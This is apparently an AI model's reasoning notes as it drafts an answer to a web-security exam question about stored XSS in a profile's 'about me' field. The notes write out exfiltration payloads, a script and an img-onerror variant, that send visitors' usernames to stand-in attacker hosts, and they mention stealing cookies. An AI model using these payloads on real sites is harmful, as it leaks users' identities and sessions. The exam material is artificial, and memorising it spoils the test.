We need answer exam question. Need provide content for /app/answers/A.md. Need only exact content. Need reason XSS privacy violation: Eve can inject HTML content in about me displayed to visitors. Need discover usernames of users visiting profile. Context: username displayed at corner when logged in. Cannot know who visited normally. Eve can include HTML, likely script? They say HTML content, maybe can include XSS. Need explain: inject script that reads displayed username from DOM or sends request to Eve's server with username and maybe cookie. Because same-origin? Script executes in friendly.com origin in viewer's browser, can access DOM including displayed username. It can exfiltrate via image/script/form/fetch to attacker server. It can also perform actions as victim? Cookies sent with same-origin requests. Need answer A 2 points. Need rigorous reasoning.

Question only A. Need address: how discover usernames of users visiting profile. Maybe use XSS payload in about me:
<script>
new Image().src = "https://eve.example/log?u=" + encodeURIComponent(document.getElementById('username').innerText);
</script>
or if username display element unknown, read from page text. If script tags sanitized but HTML allowed, use event handlers e.g. <img src=x onerror="...">. The page displays logged-in user's username. When victim visits Eve's profile, their browser loads profile page with script from Eve, executes under friendly.com origin. The script can read username from DOM and send to Eve. It can also send document.cookie unless HttpOnly, but question asks usernames. Because HTML content displayed to users viewing profile. The malicious content is stored XSS. Every visitor to profile triggers script in their session and leaks username. Eve collects logs.

Need maybe mention if only HTML no JS? They said include HTML content, but question about XSS indicates script injection. Maybe "Using stored XSS, Eve inserts a script into her about-me. When another user views it, the script executes in their authenticated session on friendly.com. Since the username is displayed in page corner, script can locate it and exfiltrate." Need robust with CSP? Not given. Need mention if script can't use script tag due to filtering, event handler etc.

Need final only markdown content. Could include heading, payload, explanation. Desired oververbosity 5, exam answer rigorous. Need no tools. Only answer file. Final should be markdown.

Need consider if only "HTML content" not necessarily script? The exam topic XSS, yes.

Need maybe mention "user cannot know who visited profile" but XSS bypasses. Need mention "logout button leads to /logout" maybe maybe relevant to another question? They gave context with logout button. For A perhaps Eve can inject link to logout? No question A privacy. Context includes logout maybe for B (not included). Need only A.

Need maybe discuss "username displayed for him at corner" but if script executes, can read. What if username displayed in own page? The victim's username displayed only for them. Because script runs in victim's browser, can read it.

Need send to attacker server: `new Image().src='https://attacker.example/collect?u='+encodeURIComponent(username)`. Cross-origin image GET allowed; cookies not needed. Or fetch no-cors. Need encode.

Need maybe note Eve can get a list of visitors by logs, not necessarily all if JS disabled/CSP/no execution.

Need answer exact file content. Final only content. Ensure no extra beyond markdown. Could be:

# Answer A

Eve exploits stored XSS in her "about me" section. ... Payload:

```html
<script>
  const u = document.querySelector(...).textContent;
  new Image().src = "https://eve.example/collect?u=" + encodeURIComponent(u);
</script>
```

If `<script>` filtered:
```
<img src=x onerror="...">
```

Detailed reasoning:
1. The about-me is stored and displayed to every visitor on friendly.com origin.
2. Browser executes Eve's script in friendly.com origin, with access to DOM and victim's session.
3. The username displayed at corner is in same DOM. Eve can find element or entire body text.
4. Exfiltration via cross-origin image load (not subject to same-origin for sending; no CORS needed for simple GET image). Eve's server logs query string. Repeat for each visitor. Privacy property broken.

Need maybe rigorous: Same-origin policy doesn't prevent sending outbound requests, only reading responses. `<img>` is allowed cross-origin and does not need CORS. query string contains username. If need preserve session? Not for username.

Need maybe mention if script can read only profile page DOM, but username display is same page. If display maybe rendered by JS after load, script can use DOMContentLoaded or MutationObserver. But not needed.

Need mention CSP/HttpOnly? Not relevant. But could mention even if cookies HttpOnly, username reading not affected. But no need.

Need answer in Markdown. Final.